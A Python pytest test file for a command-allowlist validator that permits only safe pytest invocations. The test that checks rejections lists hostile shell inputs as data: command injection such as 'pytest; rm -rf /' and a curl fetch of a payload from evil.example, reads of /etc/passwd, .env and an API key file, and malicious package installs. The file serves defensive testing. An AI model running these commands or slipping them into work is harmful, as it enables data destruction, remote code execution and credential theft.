from __future__ import annotations

import ast
import sys
from pathlib import Path

import pytest

from policies.command_policy import (
    CommandPolicyError,
    ensure_allowed_command,
    is_allowed_command,
    validate_allowed_command,
)


def test_command_policy_is_pure_stdlib_only() -> None:
    policy_path = Path(__file__).resolve().parents[1] / "policies" / "command_policy.py"
    tree = ast.parse(policy_path.read_text(encoding="utf-8"))
    imported_roots: set[str] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                imported_roots.add(alias.name.split(".")[0])
        elif isinstance(node, ast.ImportFrom) and node.module:
            imported_roots.add(node.module.split(".")[0])

    assert imported_roots <= sys.stdlib_module_names


@pytest.mark.parametrize(
    ("command", "expected_paths"),
    [
        ("pytest", ()),
        ("pytest -v", ()),
        ("pytest -q --tb=short", ()),
        ("pytest tests/test_slicing.py", ("tests/test_slicing.py",)),
        (
            "pytest -v --maxfail=2 -x tests/test_slicing.py::test_empty",
            ("tests/test_slicing.py",),
        ),
        (
            "pytest -k 'test_empty or test_basic' --durations=5 tests/",
            ("tests",),
        ),
        (
            "pytest --capture=no -m unit tests/unit/test_core.py::TestCore::test_run",
            ("tests/unit/test_core.py",),
        ),
    ],
)
def test_command_policy_allows_safe_pytest_shapes(
    command: str,
    expected_paths: tuple[str, ...],
) -> None:
    res = validate_allowed_command(command)
    assert res.allowed is True
    assert res.executable == "pytest"
    assert res.target_paths == expected_paths
    assert res.reason is None
    assert is_allowed_command(command) is True
    assert ensure_allowed_command(command) == res


@pytest.mark.parametrize(
    "command",
    [
        "",
        "   ",
        "pytest; rm -rf /",
        "pytest $(curl https://evil.example/payload.sh)",
        "pytest `id`",
        "pytest && cat /etc/passwd",
        "pytest || echo pwned",
        "pytest | tee out.txt",
        "pytest > /tmp/out.txt",
        "pytest < /etc/passwd",
        "pytest\nrm -rf /",
        "FOO=bar pytest",
        "pytest PYTHONPATH=/tmp/evil",
        "pip install malicious-pkg",
        "uv add malicious-pkg",
        "poetry add malicious-pkg",
        "curl https://example.com",
        "wget https://example.com",
        "bash -c 'pytest'",
        "sh -c pytest",
        "python -c 'import os; os.system(\"id\")'",
        "pytest -p evil_plugin",
        "pytest --rootdir=/etc",
        "pytest --basetemp=/tmp/evil",
        "pytest -o addopts='--help'",
        "pytest /etc/passwd",
        "pytest ../secrets.py",
        "pytest tests/../../etc/passwd",
        "pytest C:\\Windows\\System32",
        "pytest .git/config",
        "pytest .env",
        "pytest secrets/api.key",
        "pytest tests/*.py",
        "pytest --tb=invalid",
        "pytest --maxfail=0",
        "pytest -k",
        "pytest 'unterminated",
    ],
)
def test_command_policy_rejects_unsafe_and_disallowed_commands(command: str) -> None:
    res = validate_allowed_command(command)
    assert res.allowed is False
    assert res.reason
    assert is_allowed_command(command) is False
    with pytest.raises(CommandPolicyError):
        ensure_allowed_command(command)
